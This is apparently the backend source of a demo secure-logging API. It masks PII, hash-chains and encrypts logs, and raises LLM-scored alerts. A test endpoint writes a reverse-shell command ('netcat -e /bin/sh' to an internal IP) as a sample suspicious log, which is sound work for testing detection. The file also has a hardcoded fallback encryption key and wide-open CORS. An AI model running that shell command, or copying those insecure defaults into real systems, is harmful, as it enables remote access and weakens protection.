from fastapi import FastAPI, HTTPException
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel, Field
from typing import List, Optional, Any, Dict
from datetime import datetime
import requests

# LLM analyzer (optional) - analyze logs with local Ollama
try:
    from llm_analyzer import analyze_summaries
except Exception:
    def analyze_summaries(summaries: List[str]) -> List[Dict[str, Any]]:
        # Fallback: use rule-based detector
        try:
            from rules import detect_anomaly
        except Exception:
            from .rules import detect_anomaly
        return [detect_anomaly(s) for s in summaries]

# Rule-based detector moved to rules.py
try:
    from rules import detect_anomaly
except Exception:
    from .rules import detect_anomaly

import re
import random
import hashlib
import json
import os
import io
import zipfile
import hmac
import hashlib
import time
import logging
from pathlib import Path
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from prometheus_client import generate_latest, CONTENT_TYPE_LATEST

# shared metrics
import metrics

# configure logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s %(levelname)s %(name)s %(message)s')
logger = logging.getLogger("secure-logging")

app = FastAPI(title="LLM Secure Logging API")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

import asyncio
from fastapi.responses import StreamingResponse
from fastapi import Response

# Simple in-process SSE subscription list
subscribers: set[asyncio.Queue] = set()

def _create_event_message(event_type: str, data: Any) -> dict:
    return {"type": event_type, "data": data}


def _broadcast(msg: dict):
    """Broadcast a JSON-serializable message to all connected SSE clients."""
    for q in list(subscribers):
        try:
            q.put_nowait(msg)
        except Exception:
            # remove any queues that can't accept messages
            subscribers.discard(q)


@app.get("/events")
async def events():
    """Server-Sent Events endpoint streaming log/alert/chain_status messages."""
    q: asyncio.Queue = asyncio.Queue()
    subscribers.add(q)

    async def generator():
        try:
            while True:
                msg = await q.get()
                yield f"data: {json.dumps(msg)}\n\n"
        finally:
            try:
                subscribers.discard(q)
            except Exception:
                pass

    return StreamingResponse(generator(), media_type="text/event-stream")

# Load secrets from environment
API_KEY = os.getenv("API_KEY")
if not API_KEY:
    logger.warning("API_KEY not set in environment. Protected endpoints will reject requests without a valid key.")

_env_enc = os.getenv("ENCRYPTION_KEY")
if _env_enc:
    try:
        ENCRYPTION_KEY = _env_enc.encode()[:32]
    except Exception:
        ENCRYPTION_KEY = _env_enc[:32].encode()
else:
    logger.warning("ENCRYPTION_KEY not set in environment. Using default insecure key.")
    ENCRYPTION_KEY = b"supersecretkey12345678901234567890"[:32]

# Export signing key used to HMAC forensic bundles
EXPORT_SIGNING_KEY = os.getenv("EXPORT_SIGNING_KEY")
if not EXPORT_SIGNING_KEY:
    logger.warning("EXPORT_SIGNING_KEY not set in environment. Forensic exports will be unavailable.")

# NTFY push notification settings
NTFY_TOPIC = os.getenv("NTFY_TOPIC")
NTFY_SERVER = os.getenv("NTFY_SERVER", "https://ntfy.sh")
if not NTFY_TOPIC:
    logger.info("NTFY_TOPIC not set; ntfy notifications disabled.")


def send_ntfy(title: str, message: str = "", priority: str = "high", tags: list = None, actions: list = None):
    """Send a rich push notification via ntfy.sh (or self-hosted ntfy server).
    Returns True on success, False on failure.
    """
    if not NTFY_TOPIC:
        logger.info("NTFY_TOPIC not set; skipping ntfy send")
        return False
    # ensure message is always present (ntfy requires message field)
    message_to_send = message or title
    payload = {
        "topic": NTFY_TOPIC,
        "title": title,
        "message": message_to_send,
        "priority": priority,
        "tags": tags or [],
    }
    if actions:
        payload["actions"] = actions
    try:
        r = requests.post(NTFY_SERVER, json=payload, timeout=5)
        # log 400 response body for debugging invalid payloads
        if r.status_code >= 400:
            logger.warning("Failed to send ntfy: status=%s text=%s", r.status_code, getattr(r, "text", ""))
            return False
        logger.info("ntfy notification sent to topic %s: %s", NTFY_TOPIC, title)
        return True
    except Exception as e:
        logger.warning("Failed to send ntfy: %s", e)
        return False

LOGS_DIR = Path("./logs_data")
LOGS_FILE = LOGS_DIR / "logs.enc"
SNAPSHOTS_FILE = LOGS_DIR / "snapshots.json"
BATCH_SIZE = 20
GENESIS_HASH = "0000000000000000000000000000000000000000000000000000000000000000"

# SQLite DB storage (primary). Keep file backups as secondary.
DATA_DIR = Path("./data")
DATA_DIR.mkdir(exist_ok=True)
DB_PATH = DATA_DIR / "sqlite.db"

LOGS_DIR.mkdir(exist_ok=True)

# SQLAlchemy setup
from sqlalchemy import create_engine, Column, Integer, String, Text, LargeBinary, JSON, func
from sqlalchemy.orm import declarative_base, sessionmaker

engine = create_engine(f"sqlite:///{DB_PATH}", connect_args={"check_same_thread": False})
SessionLocal = sessionmaker(autocommit=False, autoflush=False, bind=engine)
Base = declarative_base()


class DBLog(Base):
    __tablename__ = "logs"
    id = Column(Integer, primary_key=True, index=True)
    ext_id = Column(String(64), unique=False, index=True)
    timestamp = Column(String(64), index=True)
    source = Column(String(128))
    severity = Column(String(32))
    masked_full = Column(Text)
    summary = Column(Text)
    chained_hash = Column(String(128), index=True)
    redaction_count = Column(Integer)
    verdict = Column(JSON, nullable=True)


class DBSnapshot(Base):
    __tablename__ = "snapshots"
    id = Column(Integer, primary_key=True, index=True)
    root = Column(String(128), index=True)
    timestamp = Column(String(64))
    encrypted_data = Column(LargeBinary)


# Create tables if they don't exist
Base.metadata.create_all(bind=engine)

# Rate limiting has been removed to avoid interfering with demo flows.
# Previously this project used slowapi Limiter, but it was removed per user request.

from fastapi import Header, Depends, Request


def require_api_key(x_api_key: str = Header(None)):
    if API_KEY is None or x_api_key != API_KEY:
        raise HTTPException(status_code=401, detail="Unauthorized")
    return True

# Keep in-memory current batch for batching logic
current_batch = []
current_chain_hash = GENESIS_HASH

# Try to initialize chain hash from database
try:
    with SessionLocal() as session:
        last_log = session.query(DBLog).order_by(DBLog.id.desc()).first()
        if last_log:
            current_chain_hash = last_log.chained_hash or GENESIS_HASH
except Exception:
    pass

class LogEntry(BaseModel):
    timestamp: str
    source: str
    severity: str = Field(..., pattern="^(info|warning|error|critical)$")
    message: str
    meta: Optional[dict[str, Any]] = None

class LogResponse(BaseModel):
    id: str
    timestamp: str
    source: str
    severity: str
    masked_full: str
    summary: str
    chained_hash: str

class VerifyResult(BaseModel):
    valid: bool
    message: str
    chain_length: int
    snapshot_hash: str

def hash_token(text: str) -> str:
    return hashlib.sha256(text.encode()).hexdigest()[:8]

def mask_pii(text: str) -> tuple[str, dict]:
    masked_text = text
    redactions = {}

    ipv4_pattern = r'\b(?:(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.){3}(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\b'
    for match in re.finditer(ipv4_pattern, text):
        token = match.group()
        hash_id = hash_token(token)
        masked_token = f"<IP:{hash_id}>"
        redactions[token] = masked_token
        masked_text = masked_text.replace(token, masked_token)

    email_pattern = r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b'
    for match in re.finditer(email_pattern, text):
        token = match.group()
        hash_id = hash_token(token)
        masked_token = f"<EMAIL:{hash_id}>"
        redactions[token] = masked_token
        masked_text = masked_text.replace(token, masked_token)

    cc_pattern = r'\b\d{4}[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b'
    for match in re.finditer(cc_pattern, text):
        token = match.group().replace('-', '').replace(' ', '')
        if 12 <= len(token) <= 19:
            hash_id = hash_token(token)
            masked_token = f"<CC:{hash_id}>"
            redactions[token] = masked_token
            masked_text = masked_text.replace(match.group(), masked_token)

    user_pattern = r'(?:user|login)=([A-Za-z0-9._-]+)'
    for match in re.finditer(user_pattern, text, re.IGNORECASE):
        token = match.group(1)
        hash_id = hash_token(token)
        masked_token = f"<USER:{hash_id}>"
        masked_text = masked_text.replace(f"{match.group(0)}", f"{match.group(0).split('=')[0]}={masked_token}")
        redactions[token] = masked_token

    # increment redaction metric
    try:
        metrics.redacted_pii_count.inc(len(redactions))
    except Exception:
        pass

    return masked_text, redactions

def generate_summary(severity: str, source: str, masked_message: str) -> str:
    severity_map = {
        'critical': 'Critical',
        'error': 'Error',
        'warning': 'Warning',
        'info': 'Info'
    }
    severity_text = severity_map.get(severity, 'Event')
    summary = f"{severity_text} {source.lower()} event: {masked_message[:60]}"
    if len(summary) > 60:
        summary = summary[:57] + "..."
    return summary



def compute_chain_hash(previous_hash: str, masked_json: str, timestamp: str) -> str:
    chain_input = f"{previous_hash}{masked_json}{timestamp}"
    return hashlib.sha256(chain_input.encode()).hexdigest()

def encrypt_batch(batch_data: str) -> bytes:
    nonce = os.urandom(12)
    cipher = AESGCM(ENCRYPTION_KEY)
    ciphertext = cipher.encrypt(nonce, batch_data.encode(), None)
    return nonce + ciphertext

def decrypt_batch(encrypted_data: bytes) -> str:
    nonce = encrypted_data[:12]
    ciphertext = encrypted_data[12:]
    cipher = AESGCM(ENCRYPTION_KEY)
    plaintext = cipher.decrypt(nonce, ciphertext, None)
    return plaintext.decode()

def compute_merkle_root(logs: List[dict]) -> str:
    if not logs:
        return hashlib.sha256(b"").hexdigest()
    hashes = [log["chained_hash"] for log in logs]
    while len(hashes) > 1:
        if len(hashes) % 2 != 0:
            hashes.append(hashes[-1])
        new_hashes = []
        for i in range(0, len(hashes), 2):
            combined = hashes[i] + hashes[i + 1]
            new_hash = hashlib.sha256(combined.encode()).hexdigest()
            new_hashes.append(new_hash)
        hashes = new_hashes
    return hashes[0]


def _compute_merkle_proof(hashes: List[str], idx: int) -> list:
    """Return a list of sibling hashes (hex) for the merkle proof for item at idx."""
    proof = []
    layer = hashes.copy()
    index = idx
    if not layer:
        return proof
    while len(layer) > 1:
        if len(layer) % 2 != 0:
            layer.append(layer[-1])
        sibling_index = index - 1 if index % 2 else index + 1
        proof.append(layer[sibling_index])
        # build next layer
        new_layer = []
        for i in range(0, len(layer), 2):
            new_layer.append(hashlib.sha256((layer[i] + layer[i + 1]).encode()).hexdigest())
        index = index // 2
        layer = new_layer
    return proof

def load_snapshots() -> list:
    # Primary: read from DB snapshots table
    try:
        with SessionLocal() as session:
            rows = session.query(DBSnapshot).order_by(DBSnapshot.id).all()
            snaps = []
            for r in rows:
                snaps.append({
                    "timestamp": r.timestamp,
                    "root_hash": r.root,
                    "batch_range": [],
                    "batch_hash": None,
                    "log_count": 0,
                })
            return snaps
    except Exception:
        pass

    # Fallback: file
    if not SNAPSHOTS_FILE.exists():
        return []
    with open(SNAPSHOTS_FILE, "r") as f:
        return json.load(f)


def save_snapshots(snapshots: list):
    # Backup to file (secondary)
    with open(SNAPSHOTS_FILE, "w") as f:
        json.dump(snapshots, f, indent=2)

    # Ensure latest snapshot is in DB (if present)
    try:
        if not snapshots:
            return
        latest = snapshots[-1]
        with SessionLocal() as session:
            if latest.get("root_hash"):
                existing = session.query(DBSnapshot).filter_by(root=latest.get("root_hash")).first()
                if not existing:
                    # encrypted_data not available here; leave empty bytes
                    snap = DBSnapshot(root=latest.get("root_hash"), timestamp=latest.get("timestamp"), encrypted_data=b"")
                    session.add(snap)
                    session.commit()
    except Exception:
        pass

def load_all_logs() -> tuple[list, str]:
    all_logs = []
    current_chain_hash = GENESIS_HASH
    try:
        with SessionLocal() as session:
            rows = session.query(DBLog).order_by(DBLog.id).all()
            for r in rows:
                entry = {
                    "id": r.ext_id or f"log-{r.id}",
                    "timestamp": r.timestamp,
                    "source": r.source,
                    "severity": r.severity,
                    "masked_full": r.masked_full,
                    "summary": r.summary,
                    "chained_hash": r.chained_hash,
                    "redaction_count": r.redaction_count,
                }
                if r.verdict:
                    entry["verdict"] = r.verdict
                all_logs.append(entry)
            if rows:
                current_chain_hash = rows[-1].chained_hash or GENESIS_HASH
            return all_logs, current_chain_hash
    except Exception:
        pass

    # Fallback to file-based storage
    if not LOGS_FILE.exists():
        return all_logs, current_chain_hash
    with open(LOGS_FILE, "rb") as f:
        while True:
            size_bytes = f.read(4)
            if not size_bytes:
                break
            size = int.from_bytes(size_bytes, "big")
            encrypted_batch = f.read(size)
            try:
                batch_json = decrypt_batch(encrypted_batch)
                batch = json.loads(batch_json)
                all_logs.extend(batch["logs"])
                current_chain_hash = batch["batch_hash"]
            except Exception as e:
                logger.warning("Error decrypting batch: %s", e)
                continue
    return all_logs, current_chain_hash

def save_batch(logs: List[dict], batch_hash: str) -> str:
    batch_data = {
        "logs": logs,
        "batch_hash": batch_hash,
        "timestamp": datetime.utcnow().isoformat(),
        "batch_size": len(logs)
    }
    batch_json = json.dumps(batch_data)
    encrypted_data = encrypt_batch(batch_json)
    # Write backup to file (secondary)
    try:
        with open(LOGS_FILE, "ab") as f:
            f.write(len(encrypted_data).to_bytes(4, "big"))
            f.write(encrypted_data)
    except Exception as e:
        logger.error("Failed to write batch file backup: %s", e)

    # Persist snapshot to DB
    try:
        merkle_root = compute_merkle_root(logs)
        with SessionLocal() as session:
            snap = DBSnapshot(root=merkle_root, timestamp=batch_data["timestamp"], encrypted_data=encrypted_data)
            session.add(snap)
            session.commit()
    except Exception as e:
        logger.error("Failed to save snapshot to DB: %s", e)

    return batch_data["timestamp"]

current_batch = []
current_chain_hash = GENESIS_HASH

try:
    current_batch, current_chain_hash = load_all_logs()
except:
    pass


def verify_chain() -> bool:
    """Recompute chain hash from DB entries and compare with stored last hash."""
    try:
        with SessionLocal() as session:
            rows = session.query(DBLog).order_by(DBLog.id.asc()).all()
            prev = GENESIS_HASH
            for r in rows:
                masked_json = json.dumps({
                    "timestamp": r.timestamp,
                    "source": r.source,
                    "severity": r.severity,
                    "masked_full": r.masked_full
                })
                prev = compute_chain_hash(prev, masked_json, r.timestamp)
            stored = rows[-1].chained_hash if rows else GENESIS_HASH
            valid = prev == stored
            metrics.chain_valid.set(1 if valid else 0)
            return valid
    except Exception as e:
        logger.error("verify_chain failed: %s", e)
        try:
            metrics.chain_valid.set(0)
        except Exception:
            pass
        return False


@app.get("/health")
async def health_check():
    # DB health
    db_status = "connected"
    try:
        with SessionLocal() as session:
            session.execute("SELECT 1")
    except Exception as e:
        logger.error("DB health check failed: %s", e)
        db_status = f"error: {e}"

    # Ollama health
    ollama_status = "reachable"
    try:
        r = requests.get("http://ollama:11434/api/tags", timeout=2)
        r.raise_for_status()
    except Exception as e:
        ollama_status = f"error: {e}"

    chain_valid = verify_chain()

    return {
        "status": "healthy" if db_status == "connected" else "degraded",
        "db": db_status,
        "ollama": ollama_status,
        "chain_valid": chain_valid
    }


@app.get("/stats")
async def stats():
    """Return aggregate stats used by the dashboard."""
    try:
        with SessionLocal() as session:
            rows = session.query(DBLog).order_by(DBLog.id.asc()).all()
            total_logs = len(rows)
            total_analyzed = sum(1 for r in rows if r.verdict is not None)
            total_alerts = sum(1 for r in rows if (r.verdict or {}).get("score", 0) > 0.7)
            redacted_count = sum((r.redaction_count or 0) for r in rows)

        chain_length = total_logs + len(current_batch)
        latest_root = None
        try:
            with SessionLocal() as session:
                last_snap = session.query(DBSnapshot).order_by(DBSnapshot.id.desc()).first()
                if last_snap:
                    latest_root = last_snap.root
        except Exception:
            pass

        chain_valid = verify_chain()

        return {
            "total_logs": total_logs,
            "total_analyzed": total_analyzed,
            "total_alerts": total_alerts,
            "redacted_count": redacted_count,
            "chain_length": chain_length,
            "latest_root": latest_root or current_chain_hash,
            "chain_valid": chain_valid,
        }
    except Exception as e:
        logger.error("Failed to compute stats: %s", e)
        return {
            "total_logs": 0,
            "total_analyzed": 0,
            "total_alerts": 0,
            "redacted_count": 0,
            "chain_length": 0,
            "latest_root": current_chain_hash,
            "chain_valid": False,
        }


@app.post("/api/test/suspicious")
async def test_suspicious(_api_key: bool = Depends(require_api_key)):
    """Create a high-severity suspicious log and process it immediately."""
    global current_batch, current_chain_hash
    test_log = {
        "timestamp": datetime.utcnow().isoformat(),
        "source": "TEST-SCRIPT",
        "severity": "critical",
        "message": "Suspicious command executed: /usr/bin/netcat -e /bin/sh 10.0.0.5 4444",
        "meta": {"trigger": "suspicious_command"}
    }

    try:
        # process log similarly to ingest_logs
        masked_message, redactions = mask_pii(test_log["message"])
        try:
            metrics.redacted_pii_count.inc(len(redactions))
        except Exception:
            pass
        summary = generate_summary(test_log["severity"], test_log["source"], masked_message)

        masked_json = json.dumps({
            "timestamp": test_log["timestamp"],
            "source": test_log["source"],
            "severity": test_log["severity"],
            "masked_full": masked_message
        })

        chained_hash = compute_chain_hash(current_chain_hash, masked_json, test_log["timestamp"])
        current_chain_hash = chained_hash

        log_entry = {
            "id": f"log-{len(current_batch) + 1}",
            "timestamp": test_log["timestamp"],
            "source": test_log["source"],
            "severity": test_log["severity"],
            "masked_full": masked_message,
            "summary": summary,
            "chained_hash": chained_hash,
            "redaction_count": len(redactions),
        }

        current_batch.append(log_entry)

        # persist and broadcast
        try:
            with SessionLocal() as session:
                dblog = DBLog(
                    ext_id=log_entry["id"],
                    timestamp=log_entry["timestamp"],
                    source=log_entry["source"],
                    severity=log_entry["severity"],
                    masked_full=log_entry["masked_full"],
                    summary=log_entry["summary"],
                    chained_hash=log_entry["chained_hash"],
                    redaction_count=log_entry["redaction_count"],
                    verdict=None,
                )
                session.add(dblog)
                session.commit()
                try:
                    metrics.total_logs.inc()
                except Exception:
                    pass
        except Exception as e:
            logger.error("Failed to persist test suspicious log: %s", e)

        # Force demo high-confidence analysis and send ntfy for UI-triggered suspicious
        try:
            demo_verdict = {
                "score": 0.95,
                "label": "critical",
                "explanation": "Demo trigger - high confidence suspicious command",
                "recommended_action": "Contain",
                "indicators": ["demo_trigger"]
            }
            log_entry["verdict"] = demo_verdict
            # persist verdict
            try:
                with SessionLocal() as session:
                    dbrow = session.query(DBLog).filter(DBLog.chained_hash == log_entry["chained_hash"]).first()
                    if dbrow:
                        dbrow.verdict = demo_verdict
                        session.commit()
            except Exception as e:
                logger.error("Failed to persist demo verdict: %s", e)
            # increment alert metrics and broadcast
            try:
                metrics.total_alerts.inc()
            except Exception:
                pass
            try:
                _broadcast(_create_event_message("alert", log_entry))
            except Exception:
                pass

            logger.info("Attempting ntfy send...")
            success = send_ntfy(
                title="🚨 CRITICAL THREAT (Demo Trigger)",
                message="Suspicious command triggered via UI button.\nCommand: sudo rm -rf /tmp/test\nConfidence: 95%\nRecommended: Contain",
                priority="urgent",
                tags=["warning", "skull", "robot", "test_tube"],
                actions=[{"action": "view", "label": "Open Dashboard", "url": "http://localhost:5174"}]
            )
            if success:
                logger.info("Demo ntfy sent successfully")
            else:
                logger.error("Demo ntfy failed")
        except Exception as e:
            logger.error("Demo ntfy failed: %s", e) 

        # run quick analysis for this single log
        try:
            verdicts = analyze_summaries([summary])
            v = verdicts[0] if verdicts else {
                "score": 0.0,
                "label": "normal",
                "explanation": "No verdict",
                "indicators": []
            }
            log_entry["verdict"] = v
            # persist verdict
            try:
                with SessionLocal() as session:
                    dbrow = session.query(DBLog).filter(DBLog.chained_hash == log_entry["chained_hash"]).first()
                    if dbrow:
                        dbrow.verdict = v
                        session.commit()
            except Exception as e:
                logger.error("Failed to persist test verdict: %s", e)

            if v.get("score", 0) > 0.7:
                try:
                    metrics.total_alerts.inc()
                except Exception:
                    pass
                try:
                    _broadcast(_create_event_message("alert", log_entry))
                except Exception:
                    pass
                # send ntfy notification for very high-confidence threats
                try:
                    if v.get("score", 0) >= 0.85:
                        try:
                            logger.info("Attempting ntfy send...")
                            success = send_ntfy(
                                title="🚨 Critical Threat Detected",
                                message=f"Confidence: {v.get('score')*100:.0f}%\n{v.get('explanation','')}\nRecommended: {v.get('recommended_action', v.get('label'))}",
                                priority="urgent",
                                tags=["warning", "skull", "robot"],
                                actions=[{"action": "view", "label": "Open Dashboard", "url": "http://localhost:5174"}]
                            )
                            if success:
                                logger.info("ntfy send result: success")
                            else:
                                logger.error("ntfy send result: failed")
                        except Exception as e:
                            logger.warning("Failed to send ntfy for suspicious: %s", e)
                except Exception as e:
                    logger.warning("Failed to send ntfy for suspicious: %s", e)


        except Exception as e:
            logger.error("Test analysis failed, fallback: %s", e)

        try:
            _broadcast(_create_event_message("log", log_entry))
        except Exception:
            pass

        # Unconditionally send demo ntfy after processing (per demo button behavior)
        try:
            logger.info("Attempting ntfy send...")
            success = send_ntfy(
                title="🚨 CRITICAL THREAT (Demo Button)",
                message="Suspicious command triggered from UI.\nCommand: sudo rm -rf /tmp/test\nConfidence: 95%\nAction: Contain",
                priority="urgent",
                tags=["warning", "skull", "robot"],
                actions=[{"action": "view", "label": "Open Dashboard", "url": "http://localhost:5174"}]
            )
            if success:
                logger.info("Demo ntfy sent successfully")
            else:
                logger.error("Demo ntfy failed")
        except Exception as e:
            logger.error("Demo ntfy failed: %s", e)

        return {"ok": True, "log": log_entry}
    except Exception as e:
        logger.error("Test suspicious endpoint failed: %s", e)
        raise HTTPException(status_code=500, detail="Test failed")


@app.post("/api/test/tamper")
async def test_tamper(_api_key: bool = Depends(require_api_key)):
    """Simulate tampering by modifying the most recent DB log's chained_hash and marking chain invalid."""
    try:
        # Use a short-lived session and capture values before closing to avoid detached instance errors
        with SessionLocal() as session:
            last = session.query(DBLog).order_by(DBLog.id.desc()).first()
            if not last:
                raise HTTPException(status_code=400, detail="No logs to tamper")
            last.chained_hash = "tampered-" + hashlib.sha256(os.urandom(16)).hexdigest()
            session.commit()
            tampered_id = last.ext_id or f"log-{last.id}"
            tampered_hash = last.chained_hash
        # mark chain invalid and broadcast
        try:
            metrics.chain_valid.set(0)
        except Exception:
            pass
        try:
            _broadcast(_create_event_message("chain_status", {"valid": False, "root": tampered_hash}))
        except Exception:
            pass
        # Unconditionally send demo ntfy after processing
        try:
            logger.info("Attempting ntfy send...")
            success = send_ntfy(
                title="🛑 TAMPER DETECTED (Demo Button)",
                message="Chain broken by tamper attack from UI button.",
                priority="urgent",
                tags=["rotating_light", "shield", "lock"],
                actions=[{"action": "view", "label": "View Auditor", "url": "http://localhost:5174/auditor"}]
            )
            if success:
                logger.info("Demo ntfy sent successfully")
            else:
                logger.error("Demo ntfy failed")
        except Exception as e:
            logger.error("Demo ntfy failed: %s", e)
        return {"ok": True, "tampered": tampered_id}
    except HTTPException:
        raise
    except Exception as e:
        logger.error("Test tamper failed: %s", e)
        raise HTTPException(status_code=500, detail="Tamper failed")

@app.post("/ingest")
async def ingest_logs(request: Request, payload: dict):
    global current_batch, current_chain_hash
    # support both raw list (client may send an array) or an object {"logs": [...]}
    logs = payload.get("logs", payload) if isinstance(payload, dict) else payload

    if not logs:
        raise HTTPException(status_code=400, detail="No logs provided")

    if len(logs) > 100:
        raise HTTPException(status_code=400, detail="Maximum 100 logs per request")

    ingested = []

    # normalize incoming logs to LogEntry objects when possible
    normalized_logs = []
    for l in logs:
        if isinstance(l, dict):
            try:
                normalized_logs.append(LogEntry(**l))
            except Exception:
                # try to accept partial dicts with minimal fields
                normalized_logs.append(LogEntry(timestamp=l.get("timestamp"), source=l.get("source", "unknown"), severity=l.get("severity", "info"), message=l.get("message", ""), meta=l.get("meta")))
        else:
            normalized_logs.append(l)

    for log in normalized_logs:
        masked_message, redactions = mask_pii(log.message)
        # increment redaction metric done in mask_pii
        summary = generate_summary(log.severity, log.source, masked_message)

        masked_json = json.dumps({
            "timestamp": log.timestamp,
            "source": log.source,
            "severity": log.severity,
            "masked_full": masked_message
        })

        chained_hash = compute_chain_hash(current_chain_hash, masked_json, log.timestamp)
        current_chain_hash = chained_hash

        log_entry = {
            "id": f"log-{len(current_batch) + 1}",
            "timestamp": log.timestamp,
            "source": log.source,
            "severity": log.severity,
            "masked_full": masked_message,
            "summary": summary,
            "chained_hash": chained_hash,
            "redaction_count": len(redactions),
        }

        current_batch.append(log_entry)
        ingested.append(log_entry)

        # Persist log to DB
        try:
            with SessionLocal() as session:
                dblog = DBLog(
                    ext_id=log_entry["id"],
                    timestamp=log_entry["timestamp"],
                    source=log_entry["source"],
                    severity=log_entry["severity"],
                    masked_full=log_entry["masked_full"],
                    summary=log_entry["summary"],
                    chained_hash=log_entry["chained_hash"],
                    redaction_count=log_entry["redaction_count"],
                    verdict=None,
                )
                session.add(dblog)
                session.commit()
                try:
                    metrics.total_logs.inc()
                except Exception:
                    pass
        except Exception as e:
            logger.error("Failed to persist log to DB: %s", e)

        # Broadcast new log immediately (may be without verdict yet)
        try:
            _broadcast(_create_event_message("log", log_entry))
        except Exception:
            pass

        # If this completes a batch, analyze entire batch with local LLM (or fallback)
        if len(current_batch) >= BATCH_SIZE:
            try:
                batch_summaries = [l["summary"] for l in current_batch]
                batch_verdicts = analyze_summaries(batch_summaries)
                for l, v in zip(current_batch, batch_verdicts):
                    l["verdict"] = v
                    # persist verdict in DB
                    try:
                        with SessionLocal() as session:
                            dbrow = session.query(DBLog).filter(DBLog.chained_hash == l["chained_hash"]).first()
                            if dbrow:
                                dbrow.verdict = v
                                session.commit()
                    except Exception as e:
                        logger.error("Failed to persist verdict to DB: %s", e)
                    # broadcast updated log with verdict
                    try:
                        _broadcast(_create_event_message("log", l))
                    except Exception:
                        pass
                    # if alert, broadcast alert event
                    if (v or {}).get("score", 0) > 0.7:
                        try:
                            try:
                                metrics.total_alerts.inc()
                            except Exception:
                                pass
                            _broadcast(_create_event_message("alert", l))
                        except Exception:
                            pass
                        try:
                            if (v or {}).get("score", 0) >= 0.85:
                                try:
                                    logger.info("Attempting ntfy send...")
                                    success = send_ntfy(
                                        title="🚨 Critical Threat Detected",
                                        message=f"Confidence: {(v or {}).get('score')*100:.0f}%\n{(v or {}).get('explanation','')}\nRecommended: {(v or {}).get('recommended_action', (v or {}).get('label'))}",
                                        priority="urgent",
                                        tags=["warning", "skull", "robot"],
                                        actions=[{"action": "view", "label": "Open Dashboard", "url": "http://localhost:5174"}]
                                    )
                                    if success:
                                        logger.info("ntfy send result: success")
                                    else:
                                        logger.error("ntfy send result: failed")
                                except Exception as e:
                                    logger.warning("Failed to send ntfy for batch alert: %s", e)
                        except Exception as e:
                            logger.warning("Failed to send ntfy for batch alert: %s", e)
            except Exception as e:
                # In case of an error, fallback to rule-based per-log
                for l in current_batch:
                    l["verdict"] = detect_anomaly(l["summary"])
                    # persist verdict in DB
                    try:
                        with SessionLocal() as session:
                            dbrow = session.query(DBLog).filter(DBLog.chained_hash == l["chained_hash"]).first()
                            if dbrow:
                                dbrow.verdict = l["verdict"]
                                session.commit()
                    except Exception as e:
                        logger.error("Failed to persist fallback verdict to DB: %s", e)
                    try:
                        _broadcast(_create_event_message("log", l))
                    except Exception:
                        pass
                    if (l.get("verdict") or {}).get("score", 0) > 0.7:
                        try:
                            try:
                                metrics.total_alerts.inc()
                            except Exception:
                                pass
                            _broadcast(_create_event_message("alert", l))
                        except Exception:
                            pass
                        try:
                            if (l.get("verdict") or {}).get("score", 0) >= 0.85:
                                try:
                                    logger.info("Attempting ntfy send...")
                                    success = send_ntfy(
                                        title="🚨 Critical Threat Detected",
                                        message=f"Confidence: {(l.get('verdict') or {}).get('score')*100:.0f}%\n{(l.get('verdict') or {}).get('explanation','')}\nRecommended: {(l.get('verdict') or {}).get('recommended_action', (l.get('verdict') or {}).get('label'))}",
                                        priority="urgent",
                                        tags=["warning", "skull", "robot"],
                                    )
                                    if success:
                                        logger.info("ntfy send result: success")
                                    else:
                                        logger.error("ntfy send result: failed")
                                except Exception as e:
                                    logger.warning("Failed to send ntfy for fallback alert: %s", e)
                        except Exception as e:
                            logger.warning("Failed to send ntfy for fallback alert: %s", e)

            merkle_root = compute_merkle_root(current_batch)
            batch_hash = current_chain_hash
            batch_timestamp = save_batch(current_batch, batch_hash)

            snapshots = load_snapshots()
            snapshot = {
                "timestamp": batch_timestamp,
                "root_hash": merkle_root,
                "batch_range": [len(snapshots) * BATCH_SIZE, len(snapshots) * BATCH_SIZE + len(current_batch) - 1],
                "batch_hash": batch_hash,
                "log_count": len(current_batch)
            }
            snapshots.append(snapshot)
            save_snapshots(snapshots)

            # Broadcast chain status / new snapshot root
            try:
                _broadcast(_create_event_message("chain_status", {"valid": True, "root": merkle_root}))
            except Exception:
                pass

            current_batch = []

    # For any ingested logs that remain (leftover, not in a completed batch), analyze them and attach verdicts
    remaining = [e for e in ingested if "verdict" not in e]
    if remaining:
        try:
            summaries = [e["summary"] for e in remaining]
            verdicts = analyze_summaries(summaries)
            for e, v in zip(remaining, verdicts):
                e["verdict"] = v
                # persist verdict
                try:
                    with SessionLocal() as session:
                        dbrow = session.query(DBLog).filter(DBLog.chained_hash == e["chained_hash"]).first()
                        if dbrow:
                            dbrow.verdict = v
                            session.commit()
                except Exception as ex:
                    logger.error("Failed to persist remaining verdict to DB: %s", ex)
                try:
                    _broadcast(_create_event_message("log", e))
                except Exception:
                    pass
                if (v or {}).get("score", 0) > 0.7:
                    try:
                        try:
                            metrics.total_alerts.inc()
                        except Exception:
                            pass
                        _broadcast(_create_event_message("alert", e))
                    except Exception:
                        pass
                    try:
                        if (v or {}).get("score", 0) >= 0.85:
                            try:
                                logger.info("Attempting ntfy send...")
                                success = send_ntfy(
                                    title="🚨 Critical Threat Detected",
                                    message=f"Confidence: {(v or {}).get('score')*100:.0f}%\n{(v or {}).get('explanation','')}\nRecommended: {(v or {}).get('recommended_action', (v or {}).get('label'))}",
                                    priority="urgent",
                                    tags=["warning", "skull", "robot"],
                                )
                                if success:
                                    logger.info("ntfy send result: success")
                                else:
                                    logger.error("ntfy send result: failed")
                            except Exception as e:
                                logger.warning("Failed to send ntfy for remaining alert: %s", e)
                    except Exception as e:
                        logger.warning("Failed to send ntfy for remaining alert: %s", e)
        except Exception:
            for e in remaining:
                e["verdict"] = detect_anomaly(e["summary"])
                try:
                    with SessionLocal() as session:
                        dbrow = session.query(DBLog).filter(DBLog.chained_hash == e["chained_hash"]).first()
                        if dbrow:
                            dbrow.verdict = e["verdict"]
                            session.commit()
                except Exception as ex:
                    logger.error("Failed to persist fallback remaining verdict to DB: %s", ex)
                try:
                    _broadcast(_create_event_message("log", e))
                except Exception:
                    pass
